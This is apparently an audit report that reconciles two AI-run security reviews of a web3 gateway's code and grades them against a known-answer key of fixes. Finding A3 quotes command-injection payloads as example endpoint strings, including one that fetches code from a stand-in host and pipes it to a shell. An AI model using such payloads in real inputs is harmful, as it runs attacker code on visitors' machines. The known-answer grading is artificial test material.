# Audit — 2026-12-13

Two blind adversarial reviews of the seventeen scoped files, reconciled. This document reconciles the
legs and does not fix anything: every finding below is carried on untouched for triage.

## 1. Provenance

Reproduced verbatim from the runner's provenance file.

```
audit date        2026-12-13
code commit       144ab1279e483e78295cabafcffc1454f8979d74  (dirty: no)
scope             src/core/abi.ts
                  src/core/errors.ts
                  src/core/gateway.ts
                  src/core/recipe.ts
                  src/core/ports.ts
                  src/core/resolve.ts
                  src/core/target.ts
                  src/adapters/rpc/chains.ts
                  src/adapters/rpc/fetch.ts
                  src/adapters/rpc/memory.ts
                  src/adapters/sw/boot.ts
                  src/adapters/sw/config.ts
                  src/adapters/sw/fallback.ts
                  src/adapters/sw/shell.html
                  src/adapters/sw/sw.ts
                  tools/build.ts
                  tools/inline.ts
blind tree        6f1d811d928889402d1d11046737e045ed8f1852 (scoped files only; hashes in BLIND.md)
skill             none — web-security prompt, audits/prompts/leg.md
leg 1 requested   codex gpt-5.6-sol · effort high · 1 pass
leg 1 cli         codex-cli 0.174.0
leg 1 observed    model: gpt-5.6-sol · reasoning effort: high
leg 1 wall        342s (exit 0)
leg 1 tokens      70,123
leg 2 requested   claude opus · 1 pass
leg 2 cli         2.1.346 (Claude Code)
leg 2 observed    "model":"claude-opus-5-5"
leg 2 wall        520s (exit 0)
leg 2 tokens      "output_tokens":1084
```

**Input read.** Both leg directories hold a non-empty `full-report.md` (8,453 and 23,201 bytes).
Before deduplication: **leg 1 (codex) reported 6 findings** (F1 High, F2–F4 Medium, F5–F6 Low) plus a
"Reviewed surface conclusions" section; **leg 2 (claude) reported 13 findings** (F1–F2 Medium, F3–F9
Low, F10–F13 Info) plus a "Surfaces examined with no defect found" section. Leg 2's F5 and F7 each
bundle more than one mechanism and are split below. They reduce to **15 distinct findings**.

**Line numbers.** Every citation spot-checked against the code at the review commit matches, in both
legs (`recipe.ts:48`, `fetch.ts:69` and `:85`, `sw.ts:52`, `target.ts:91` and `:195`, `boot.ts:85`,
`fallback.ts:72-73`).

**Relation to earlier audits.** Where a finding repeats one from 2026-11-20, 2026-11-21 or
2026-11-21b, its entry names the earlier number. Two files are new to the scope this run,
`src/core/gateway.ts` and `src/core/recipe.ts`; `src/adapters/rpc/chains.ts` is `tools/chains.ts`
moved. The one finding new in kind this run (A3) is in `recipe.ts`.

## 2. Findings

Both legs used Critical / High / Medium / Low; leg 2 adds Info. Leg 1 grades by impact class with a
prerequisite qualifier. Leg 2 grades by which party creates the trust boundary and whose assets it
reaches, and puts any boundary "the project creates by configuration or deployment choice" at Medium
at most. Where they differ, the entry says which reading is adopted and why. Leg identifiers are each
leg's own; the A-numbers are this document's.

### 2.1 High

#### A1 — Several chains of one project share one origin; any configured chain's contract controls every other chain's state

- **Where:** `pinnedTarget`, `src/core/target.ts:195-226` (leg 1 cites `:195`); contract-chosen content type `src/core/resolve.ts:76-87`; the acknowledgement at `target.ts:21-29`.
- **Found by:** both (leg 1 F1, leg 2 F1). **Severity:** leg 1 High, leg 2 Medium. **Adopted: High.** Leg 2's Medium follows from its scale's rule that a boundary created by configuration is Medium at most, not from any mitigation; the capabilities it lists are the same as leg 1's. The code property is unchanged since 2026-11-21b A1, 2026-11-21 F1 and 2026-11-20 F1, all adopted High, and nothing in this run's reports lowers it.
- **What:** chains are told apart by first path segment, which is not a browser boundary. A document any configured contract serves as `text/html` or SVG has same-origin rights over every other chain's storage, can frame another chain's root (the root's `frame-ancestors 'self'` names the shared origin) and script into it, can use wallet (EIP-1193) and other permissions granted to the origin, and can `unregister()` the shared worker. Leg 2 adds that nothing in `tools/build.ts:51-64` warns the deployer about the mix of chains.
- **Cost:** the origin is only as safe as the weakest configured chain, typically a testnet deployment beside a mainnet one.

### 2.2 Medium

#### A2 — Unpinned host form: every contract shares a registrable domain with the others and with the base

- **Where:** host form `src/core/target.ts:86-95` (leg 1 cites `:91`).
- **Found by:** both (leg 1 F2, leg 2 F2). **Severity:** leg 1 Medium, leg 2 Medium. **Adopted: Medium.** The legs agree. Repeats 2026-11-21b A2, 2026-11-21 F3, 2026-11-20 F6. This is the first run in which leg 1 reports it.
- **What:** unless the base is on the Public Suffix List, a contract's script can set `Domain=<base>` cookies that every sibling contract origin and the apex receive (cookie tossing; blocking `Set-Cookie` headers does not stop `document.cookie`). Leg 2 adds that requests to other services under the base are same-site, so `SameSite` cookies go with them; that contracts share a renderer process under site isolation; and `document.domain` in engines that still honour it.
- **Cost:** one hostile contract can plant state in every other contract and, if the base is the project's main domain, in its other services. Engine behaviour is from both legs' knowledge and was not run.

### 2.3 Low

#### A3 — The published recipe interpolates an endpoint into a shell command unquoted

- **Where:** `writeRecipe`, `src/core/recipe.ts:48-49`; the raw string kept by `parseChains`, `src/adapters/rpc/chains.ts:44-55`; `tools/build.ts:94`.
- **Found by:** both (leg 1 F3, leg 2 F5 first half). **Severity:** leg 1 Medium, leg 2 Low. **Adopted: Low.** The input is the deployer's chains file, and the party who can write it already publishes the page and chooses its contract; leg 1 itself notes the build does not execute the payload. 2026-11-21b adopted Low for operator-supplied build input on the same reasoning (A4, A5). New this run: `recipe.ts` is new to the scope.
- **What:** `parseChains` accepts any string `new URL()` parses as `https:` and stores the original string, and the recipe prints it after `--rpc-url` in two `cast` lines in the shell's `<noscript>` block, escaped for HTML only. Both legs' payloads (`https://rpc.example/; touch /tmp/gw44-proof #` and `https://rpc.example/$(curl${IFS}-s${IFS}evil.example|sh)`) parse as `https:` URLs; that was confirmed with a one-line Node check when this document was written.
- **Cost:** a hostile or templated chains file puts a command into the instructions a visitor is told to paste.

#### A4 — Endpoint count multiplies the per-endpoint timeout, and a stalled first endpoint costs every call

- **Where:** `src/adapters/rpc/fetch.ts:85-92` (leg 1 cites `:85`), per-call `AbortSignal.timeout` at `:62`.
- **Found by:** both (leg 1 F4, leg 2 F7 "Stalls"). **Severity:** leg 1 Medium, leg 2 Low. **Adopted: Low.** This is prior known answer #18, whose bound the doc comment in `fetch.ts` states and assigns to M04; 2026-11-21 F8 and 2026-11-21b A3 adopted Low for the same mechanism, and neither leg adds anything that raises it. Leg 2's addition, that one stalled first endpoint alone costs every call 10 s because failover keeps no memory, repeats 2026-11-20 F11.
- **What:** each endpoint gets a fresh 10 s abort and the list is tried serially from the first, so `n` hanging endpoints hold a call for `n × 10 s`.

#### A5 — The chains file admits endpoints unfit for a public deployable: loopback `http:`, credentials and keys in the URL

- **Where:** `src/adapters/rpc/chains.ts:50`; compiled in at `tools/build.ts:30,76`; failures swallowed at `src/adapters/rpc/fetch.ts:88-91`.
- **Found by:** leg 2 alone (F4, and F5 second half). **Severity:** leg 2 Low. **Adopted: Low.** Repeats 2026-11-21b A4.
- **What:** `http://127.0.0.1:8545` validates in every build, so if shipped first, every visitor's `eth_call` goes to whatever listens on their own loopback, which then supplies the document (CORS and Private Network Access narrow this in some browsers). `https://user:key@…` validates, is dead in every browser because `Request` rejects credentialed URLs, and is still published in both bundles and the recipe. A path-embedded API key is published with no warning.

#### A6 — A document that carries the boot script loops `eth_call` + `document.write` without bound

- **Where:** `src/adapters/sw/boot.ts:27-36,85,101`, `:59-61`; `src/adapters/sw/fallback.ts:77-90`, against the comment at `fallback.ts:72-73`.
- **Found by:** leg 2 alone (F9). **Severity:** leg 2 Low. **Adopted: Low.** New in mechanism: 2026-11-21b A14 concerned writing the counter, this concerns re-running the boot script.
- **What:** `attempt()` restamps on every boot, so once the count reaches `MAX_ATTEMPTS` every boot inside the window keeps it there, and nothing checks for a controller. A contract whose `html()` returns the gateway's own shell reloads twice under the worker, then `renderInline` writes the shell, whose inline boot script runs again, finds the counter tripped and renders inline again, indefinitely. That contradicts the comment's "cannot … drive it in a loop", though a contract can burn its own visitors' CPU directly. Leg 2 also describes an honest-path loop, where page loads slower than about 5 s with a ready but non-controlling worker never trip the guard; that rests on timing it did not run.

#### A7 — The loopback path form puts any contract's script on `localhost`, which shares cookies and site with every local dev server

- **Where:** `src/core/target.ts:97-104`, `:57-64`; shipped in every unpinned bundle via `src/adapters/sw/config.ts:23-25`.
- **Found by:** leg 2 alone (F3). **Severity:** leg 2 Low. **Adopted: Low.** 2026-11-21 F1 noted the path form shares one origin across contracts; the port-agnostic cookie and same-site reach is new this run.
- **What:** cookies ignore the port, so a contract opened at `http://localhost:8080/1/0x…/` reads non-`HttpOnly` cookies of any `localhost:*` server, can set cookies they receive, and sends same-site state-changing requests to them. A reused port's `localStorage` may hold another project's tokens.

#### A8 — Any JSON-RPC error whose message contains "revert" stops failover and becomes a 404

- **Where:** `src/adapters/rpc/fetch.ts:39-41`, `:89`.
- **Found by:** leg 2 alone (F7 "Vetoes"). **Severity:** leg 2 Low. **Adopted: Low.** Repeats 2026-11-21b A8, 2026-11-21 F9, 2026-11-20 F12.
- **What:** a broken first endpoint whose free-text error mentions "revert", or returns `code: 3`, turns every resource on its chain into "the contract does not serve this resource" while healthy endpoints are never asked.

#### A9 — The RPC response cap is per call; `JSON.parse` and the success path multiply it inside the shared worker

- **Where:** `src/adapters/rpc/fetch.ts:20-36`, `:70-71`, `:54`.
- **Found by:** leg 2 alone (F6). **Severity:** leg 2 Low. **Adopted: Low.** A hostile endpoint can already choose the document, which dominates. Repeats 2026-11-21b A7 and 2026-11-21 F5.
- **What:** a 16 MiB body of nested empty arrays parses into millions of heap objects before the reply's shape is checked, and a legitimate 16 MiB result is held three times over. With no concurrency limit, a page's sub-resources multiply this until the worker, which serves every tab of the origin, is killed. Leg 2's heap figures are estimates and were not run.

#### A10 — A non-2xx endpoint response body is never cancelled

- **Where:** `src/adapters/rpc/fetch.ts:69`.
- **Found by:** both (leg 1 F5, leg 2 F7 "Unread bodies"). **Severity:** leg 1 Low, leg 2 Low. **Adopted: Low.** The legs agree. Repeats 2026-11-21b A9, 2026-11-21 F7, 2026-11-20 F10.
- **What:** `callOne` throws on `!res.ok` without `res.body.cancel()`, so the stream and connection stay open until the 10 s abort while failover has moved on.

#### A11 — The visitor's query string goes to third-party RPC operators in calldata

- **Where:** `src/core/target.ts:88,196`; `src/core/resolve.ts:68`; `src/core/abi.ts:98-101`.
- **Found by:** leg 2 alone (F8). **Severity:** leg 2 Low. **Adopted: Low.** Repeats 2026-11-20 F14, which left to triage whether ERC-5219's own parameter encoding makes this a documented property rather than a defect.
- **What:** every query parameter on a non-root URL, including OAuth `code`/`state` or invite tokens, is ABI-encoded into the `eth_call` the endpoint operator receives with the visitor's IP. `referrerPolicy: "no-referrer"` does not cover the payload.

### 2.4 Info

#### A12 — HEAD runs a full chain read and is answered with a body

- **Where:** `src/adapters/sw/sw.ts:28-31`, `:35`, `:52`.
- **Found by:** both (leg 1 F6, leg 2 F12). **Severity:** leg 1 Low, leg 2 Info. **Adopted: Info.** Leg 1's cost is that the browser rejects a body-bearing response to HEAD as a network error. That was not run, and the Fetch standard's main fetch sets the response body to null for a HEAD request, which points the other way; this document does not resolve it. What both legs agree on is that HEAD pays a full `eth_call`, which 2026-11-21 F11 and F16 already record. Leg 2 adds that the `unnamed` branch's `fetch(url)` drops method and headers but is unreachable (2026-11-21b A18).

#### A13 — A non-GET navigation from a contract page reaches the static host's boot page, which reloads it

- **Where:** `src/adapters/sw/sw.ts:52`; `src/adapters/sw/boot.ts:85-101`.
- **Found by:** leg 2 alone (F10). **Severity:** leg 2 Info. **Adopted: Info.**
- **What:** on a host that answers POST to unknown paths with the shell, a `<form method=post>` in a contract document lands on the boot page, which runs controlled, registers and calls `location.reload()`, prompting resubmission and counting towards A6's guard.

#### A14 — What the contract-header allowlist lets through, and one inert entry

- **Where:** `src/core/resolve.ts:10-22`, `:76-85`.
- **Found by:** leg 2 alone (F11). **Severity:** leg 2 Info. **Adopted: Info.** The inert `access-control-allow-origin` repeats 2026-11-21b A16; sub-path framing repeats 2026-11-21b A6.
- **What:** `content-type` is unvalidated, which is what makes A1 possible; `content-disposition` lets a contract serve downloads from the project's domain; `access-control-allow-origin` cannot take effect. Sub-paths carry no `frame-ancestors` unless the contract sets one.

#### A15 — One contract, unboundedly many origins, in the host form

- **Where:** `src/core/target.ts:87-95`.
- **Found by:** leg 2 alone (F13). **Severity:** leg 2 Info. **Adopted: Info.** Repeats 2026-11-20 F16.
- **What:** only the first two labels are read, so a trailing dot or deeper wildcard labels give the same contract new origins with fresh storage and permission state.

## 3. Agreement and disagreement

**Overlap.** Six of the 15 distinct findings were reported by both legs: A1, A2, A3, A4, A10, A12.
That is all six of leg 1's findings and six of leg 2's thirteen. A5–A9, A11 and A13–A15 are leg 2's
alone. Leg 1 has no finding the other leg missed, which no earlier run recorded. This is also the
first run in which leg 1 reports the host-form shared site (A2).

**Severity on the shared findings.** The legs agree on A2 (Medium) and A10 (Low). They differ by one
step on the other four, leg 1 higher each time: A1 (High against Medium; adopted High), A3 and A4
(Medium against Low; adopted Low), A12 (Low against Info; adopted Info). The reasons are in each
entry. Leg 1 grades by impact class; leg 2 caps whatever the deployer's own configuration creates.
This document followed leg 2 where the input is the deployer's (A3, A4) and leg 1 where the code
property, not the input, decides (A1). Neither the higher nor the lower grade was the rule.

**Single-leg findings: genuine miss or false positive.** From the reports alone:

- **A5, A8, A9** look like genuine misses by leg 1. Each follows from the cited lines and each was reported in at least one earlier run. Leg 1's note that "endpoint schemes are validated" does not consider loopback `http:` or credentials.
- **A6** is plausible and new. It follows from `boot.ts` and the shell's inline `<script>` at `shell.html:13`. Leg 1 says the counter "is a loop-suppression mechanism, not a security boundary", which neither covers nor contradicts it.
- **A7** is plausible. Leg 1 describes the path form as loopback-only and does not consider what else shares `localhost`.
- **A11, A13–A15** are leg 2's lower-graded items, mostly repeats; leg 1 is silent on them.
- **A12** is the one place a leg's stated cost may be a false positive: leg 1's "network error" for HEAD (see the entry).

**No contradiction between legs.** Neither leg's report contradicts a finding of the other.

**Coverage both legs reported clean.** Both traced URL-to-contract selection in all three shapes and
found no URL that reaches an unconfigured contract, including percent-encoded first segments. Both
found every constructed redirect on-origin, with the query and fragment kept. Both found the ABI
decoder bounds-checked, with words limited to safe integers and header count and bytes capped. Both
found the `define` substitutions JSON-safe and the inline escape HTML-safe. Both found the worker's
own path reserved in raw and decoded form.

## 4. Grading against the known answer

This run's eight known answers are **fixes**. Each leg is graded **silent**, **re-reported** (a false
positive) or **confirmed**, per `audits/KNOWN_ANSWER.md`. **Neither leg re-reported any of the eight
as open**, and neither made the `__proto__`-sets-the-prototype claim the chains-file item warns
about. Leg 2 mentions `__proto__` once, saying `parsePins`/`parseChains` reject it as a key, which is
correct.

### 1. A root document's framing rule (#57) — `src/core/resolve.ts` `html()` / `ROOT_FRAME_POLICY`

- **Leg 1: confirmed, with a narrower gap.** F1 (A1): "The root page's `frame-ancestors 'self'` policy also permits framing by a sibling chain because that sibling is 'self'." That is the item's listed narrower form. Its notes add "Root bytes are always served as UTF-8 HTML with fixed headers."
- **Leg 2: confirmed, with a narrower gap.** F1 (A1) gives the same sibling-framing gap; its no-finding section says the fallback honours the root's `frame-ancestors 'self'` "more strictly than required"; F11 (A14) notes sub-paths carry no policy by default, "documented".

### 2. The worker's own path (#62) — `src/adapters/sw/sw.ts` `fetch` listener, `SW_PATH`

- **Leg 1: confirmed.** "reserves both raw and once-decoded forms of `/gw44-sw.js`".
- **Leg 2: confirmed, with a narrower statement.** "the worker's own path is reserved by its decoded form"; "the worker script fetch and update bypass the handler, and the static host has no other JavaScript file, so a contract cannot get a script of its own registered as a worker". The second is close to the item's "no other gateway-owned path" form, stated as a clean result.

### 3. The boot reload counter (#59) — `src/adapters/sw/fallback.ts` `attemptsFrom` / `attemptsValue`

- **Leg 1: silent, and not a re-report.** It says "The session-storage counter is mutable by that document and is therefore a loop-suppression mechanism, not a security boundary." That does not name the strict parse or the deny-only outcome, and does not claim the counter is unvalidated or can license a reload. It is recorded as silent rather than stretched into a confirmation.
- **Leg 2: confirmed, with a new finding in the same file.** "Contract-written `sessionStorage` can at most force an inline render" names the item's narrower form, that a document can still deny the reload. F9 (A6) is a different mechanism, a document that carries the boot script re-running it, and is graded on its own as a finding, not as a re-report.

### 4. The inlined boot bundle (#58) — `tools/inline.ts` `inlineBoot`

- **Leg 1: confirmed.** "the inline-script transform neutralizes HTML script termination sequences in the generated boot bundle."
- **Leg 2: confirmed.** "`inlineBoot` escapes `</script` case-insensitively and `<!--`, which are the only two ways out of script data", and notes the markers use function replacements.

### 5. The chains file (#63) — `src/adapters/rpc/chains.ts` `parseChains` / `readChains`

- **Leg 1: confirmed, with a narrower gap.** It names the validation ("endpoint schemes are validated"), and F3 (A3) reports that `parseChains` keeps the original string of any `https:` URL, which reaches a shell context. That is a narrower gap left by the validator, not a claim that the file is unvalidated.
- **Leg 2: confirmed, with narrower gaps.** F4 and F5 (A5) report loopback `http:` accepted in every build and credentials and API keys published in the deployable, the latter one of the item's listed forms; F5 also reports the shell context (A3).

### 6. An empty `GW44_PIN` or `GW44_CONFIG` (#73) — `tools/build.ts`

- **Leg 1: silent.**
- **Leg 2: silent.**

### 7. The build's gates run before it writes (#74) — `tools/build.ts`

- **Leg 1: silent.**
- **Leg 2: silent.**

### 8. The sentence on an unconfigured path (#82) — `src/adapters/sw/boot.ts`, the `catch` around `targetOf`

- **Leg 1: silent.** It says other segments "return 404 without an RPC call", which is about routing, not the shell's sentence.
- **Leg 2: silent.** "Error text is written via `textContent`" is about how it is shown, not the distinction.

**Summary:**

| Known answer | Leg 1 (codex) | Leg 2 (claude) |
|---|---|---|
| 1. root framing rule (#57) | confirmed, narrower (sibling framing) | confirmed, narrower (sibling framing) |
| 2. worker's own path (#62) | confirmed | confirmed |
| 3. boot reload counter (#59) | silent (not a re-report) | confirmed, narrower (deny reload); new finding A6 |
| 4. inlined boot bundle (#58) | confirmed | confirmed |
| 5. chains file (#63) | confirmed, narrower (raw string to shell) | confirmed, narrower (loopback, credentials) |
| 6. empty variable (#73) | silent | silent |
| 7. gates before write (#74) | silent | silent |
| 8. unconfigured-path sentence (#82) | silent | silent |

Re-reports: **none in either leg**. Leg 1 confirmed four of eight and leg 2 five of eight. Both legs
were silent on #73, #74 and #82. Against 2026-11-21b, leg 1 lost its #59 and #74 confirmations.

**Earlier known answers.** Not re-graded here. For the record: both legs reported #18's accumulating
timeout as a finding (A4); neither mentioned #36's favicon call.

## 5. Legs

**Leg 1 — codex, gpt-5.6-sol** ([`gpt-5.6-sol/`](gpt-5.6-sol/full-report.md)). It produced **6
findings** (1 High, 3 Medium, 2 Low), each with a one-line reproduction, and a section of reviewed
surface conclusions. Its report does not say what it ran or could not run. It re-reported none of the
eight fixes, confirmed four, and was silent on four.

**Leg 2 — claude, opus** ([`opus/`](opus/full-report.md)). It read the seventeen scoped files and
left the tree untouched. Verbatim: "**What I could not run:** nothing was executed. There is no
browser, no `node_modules`, no network, and the tree I was given has no tests, so every claim below
comes from reading the 17 scoped files. Browser behaviour that a finding depends on (cookie scoping,
how `fetch()` treats URLs that carry credentials, `document.write` script execution, `JSON.parse`
heap cost) is stated from platform semantics, not observed." It produced **13 findings** (2 Medium,
7 Low, 4 Info) and a section of surfaces with no defect found. It re-reported none of the eight
fixes, confirmed five, and was silent on three. The provenance records 1,084 output tokens for this
leg against a 23,201-byte report, the same mismatch 2026-11-21b recorded; this document does not
resolve it.
